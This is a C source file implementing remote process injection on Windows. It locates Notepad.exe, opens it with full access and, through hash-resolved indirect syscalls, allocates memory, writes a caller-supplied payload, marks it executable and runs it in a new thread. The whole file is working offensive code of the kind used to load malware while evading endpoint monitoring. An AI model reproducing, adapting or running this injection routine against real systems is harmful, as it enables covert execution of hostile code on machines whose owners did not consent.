#include "Syscalls.h"

HANDLE
FetchRemoteProcessHandle // too lazy to make an ntapi variant
(
	_In_ LPCWSTR TargetProcess
)
{

	HANDLE			SnapHandle = NULL;
	HANDLE			ProcessHandle = NULL;
	PROCESSENTRY32W pe32 = { 0 };

	pe32.dwSize = sizeof(pe32);

	if ((SnapHandle = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0)) == NULL)
	{
		PRINT_ERROR("CreateToolhelp32Snapshot");
		return NULL;
	}

	if (!Process32FirstW(SnapHandle, &pe32))
	{
		PRINT_ERROR("Process32FirstW");
		CloseHandle(SnapHandle);
		return NULL;
	}

	do
	{
		if (_wcsicmp(pe32.szExeFile, TargetProcess) == 0)
		{

			if ((ProcessHandle = OpenProcess(PROCESS_ALL_ACCESS, FALSE, pe32.th32ProcessID)) == NULL)
			{
				PRINT_ERROR("OpenProcess");
				CloseHandle(SnapHandle);
				return NULL;
			}

			CloseHandle(SnapHandle);

			return (ProcessHandle != NULL) ? ProcessHandle : NULL;

			break;
		}

	} while (Process32NextW(SnapHandle, &pe32));


	if (SnapHandle != NULL && SnapHandle != INVALID_HANDLE_VALUE)
		CloseHandle(SnapHandle);

	return NULL;

}

BOOLEAN
RemoteIndirectSyscallInjection
(
	_In_ PVOID Payload,
	_In_ SIZE_T PayloadSize
)
{

	NTSTATUS			Status			= STATUS_SUCCESS;
	BOOLEAN				State			= TRUE;

	HANDLE				ProcessHandle	= NULL;
	HANDLE				ThreadHandle	= NULL;
	PVOID				PayloadBuffer	= NULL;

	DWORD				OldProtection	= 0;
	SIZE_T				BytesWritten	= 0;
	SIZE_T				RegionSize		= PayloadSize;

	OBJECT_ATTRIBUTES	OA				= { 0 };

	RtlSecureZeroMemory(&OA, sizeof(OBJECT_ATTRIBUTES));
	OA.Length = sizeof(OBJECT_ATTRIBUTES);

	if ((ProcessHandle = FetchRemoteProcessHandle(L"Notepad.exe")) == NULL)
	{
		PRINT_ERROR("FetchRemoteProcessHandle");
		return FALSE;
	}

	RUN_SYSCALL(Status, NtAllocateVirtualMemory_HASH, ProcessHandle, &PayloadBuffer, 0, &PayloadSize, (MEM_COMMIT | MEM_RESERVE), PAGE_READWRITE);
	if (Status != STATUS_SUCCESS)
	{
		NT_ERROR("NtAllocateVirtualMemory");
		State = FALSE; goto _END_FUNC;
	}

	INFO("Payload Address: [0x%p]", PayloadBuffer);

	RUN_SYSCALL(Status, NtWriteVirtualMemory_HASH, ProcessHandle, PayloadBuffer, Payload, RegionSize, &BytesWritten);
	if (Status != STATUS_SUCCESS)
	{
		NT_ERROR("NtWriteVirtualMemory");
		State = FALSE; goto _END_FUNC;
	}

	INFO("Wrote %zu Bytes to Target Process", BytesWritten);

	RUN_SYSCALL(Status, NtProtectVirtualMemory_HASH, ProcessHandle, &PayloadBuffer, &PayloadSize, PAGE_EXECUTE_READ, &OldProtection);
	if (Status != STATUS_SUCCESS)
	{
		NT_ERROR("NtProtectVirtualMemory");
		State = FALSE; goto _END_FUNC;
	}

	RUN_SYSCALL(Status, NtCreateThreadEx_HASH, &ThreadHandle, THREAD_ALL_ACCESS, &OA, ProcessHandle, PayloadBuffer, NULL, 0, 0, 0, 0, NULL);
	if (Status != STATUS_SUCCESS)
	{
		NT_ERROR("NtCreateThreadEx");
		State = FALSE; goto _END_FUNC;
	}

	INFO("Created New Thread: [0x%p]", ThreadHandle);
	INFO("Waiting...");

	RUN_SYSCALL(Status, NtWaitForSingleObject_HASH, ThreadHandle, FALSE, NULL);
	if (Status != STATUS_SUCCESS)
	{
		NT_ERROR("NtWaitForSingleObject");
		State = FALSE; goto _END_FUNC;
	}

	OKAY("Done!");

_END_FUNC:

	if (PayloadBuffer != NULL)
		VirtualFree(PayloadBuffer, 0, 0);

	if (ProcessHandle != NULL && ProcessHandle != INVALID_HANDLE_VALUE)
		CloseHandle(ProcessHandle);

	if (ThreadHandle != NULL && ThreadHandle != INVALID_HANDLE_VALUE)
		CloseHandle(ThreadHandle);

	return State;

}